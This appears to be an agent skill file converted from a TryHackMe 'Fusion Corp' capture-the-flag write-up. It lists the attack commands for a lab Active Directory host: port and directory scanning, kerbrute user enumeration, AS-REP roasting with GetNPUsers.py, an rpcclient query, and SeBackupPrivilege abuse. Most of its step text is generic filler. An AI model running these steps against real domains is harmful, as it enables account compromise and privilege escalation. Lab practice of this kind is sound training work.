---
id: challenge-fusion-corp-ac7a77
name: Fusion Corp
description: Public write-up for Fusion Corp.
category: crypto
triggers: [fusion corp, hash_cracking, unknown, fusion, corp]
tools: [nmap, gobuster, file, hashcat, john, evil-winrm]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: slowdeb-tryhackme-8691b2a1ade4
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket]
---
# Fusion Corp

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `slowdeb-tryhackme-8691b2a1ade4.json` (`TECH-9BDF200E1A6CA091`)
**Source validation:** `imported`

## When to use

- Fusion Corp
- hash_cracking
- Unknown

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
nmap -sV -sC -p- fusioncorp.thm -oN nmap.txt

-sV    →  Probe open ports to determine service
-sC    →  Scan using the default set of scripts
-p-    →  Scan all ports
-oN   →  Save the ouput of the scan in a file
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```bash
gobuster dir --wordlist /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt --url http://fusioncorp.thm -x .txt,.cgi,.php,.log,.bak,.xxx,.old

dir             → Uses directory/file enumeration mode
--wordlist  → Path to wordlist
--url           → specifies the path of the target url we want to find any hidden directories
-x              → Search for all files with the specified extentions
```

### 3. Documented command 3

Run the documented command 3 and inspect its output.

```bash
./kerbrute_linux_amd64 --dc ip_target -d fusion.corp userenum users.txt
```

### 4. Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** GetNPUsers.py -no-pass -dc -ip ip_target_machine fusion.corp/lparker

### 5. Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** rpcclient -U lparker ip_target_machine queryuser jmurphy

### 6. Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** Copy-FileSeBackupPrivilege .\flag.txt C:\Users\jmurphy\flag.txt -Overwrite

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
